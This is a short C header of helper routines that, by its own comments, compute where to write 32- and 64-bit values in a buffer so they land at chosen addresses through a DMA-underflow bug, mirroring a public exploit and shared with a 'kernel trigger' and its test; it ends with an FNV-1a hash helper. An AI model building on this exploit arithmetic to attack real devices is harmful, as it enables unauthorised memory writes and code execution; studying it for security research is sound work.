/* Pure payload math shared by the kernel trigger and its host-only test. */
#ifndef SE2020_PAYLOAD_MATH_H
#define SE2020_PAYLOAD_MATH_H

#include <stddef.h>
#include <stdint.h>
#include <string.h>

/* This mirrors the unusual DMA-underflow write order in the public exploit. */
static inline void se2020_set32(uint32_t *buf, uint64_t start, uint64_t addr,
                                uint32_t val)
{
    uint32_t off = (uint32_t)(start - addr);
    uint32_t group = off / (4 * 3);
    uint32_t left = off % (4 * 3);
    uint32_t ov_off;

    if (left)
        group += 1;

    ov_off = group * 3 + (left ? (12 - left) / 4 : 0) - 3 - 1;
    buf[ov_off] = val;
}

static inline void se2020_set64(uint32_t *buf, uint64_t start, uint64_t addr,
                                uint64_t val)
{
    se2020_set32(buf, start, addr, (uint32_t)val);
    se2020_set32(buf, start, addr + 4, (uint32_t)(val >> 32));
}

static inline void se2020_setmany(uint32_t *buf, uint64_t start, uint64_t addr,
                                  const void *data, size_t len)
{
    size_t i;

    for (i = 0; i + 4 <= len; i += 4) {
        uint32_t val;

        memcpy(&val, (const uint8_t *)data + i, sizeof(val));
        se2020_set32(buf, start, addr + i, val);
    }
}

static inline uint32_t se2020_payload_fnv1a(const void *data, size_t len)
{
    const uint8_t *p = data;
    uint32_t hash = 2166136261u;
    size_t i;

    for (i = 0; i < len; i++) {
        hash ^= p[i];
        hash *= 16777619u;
    }
    return hash;
}

#endif
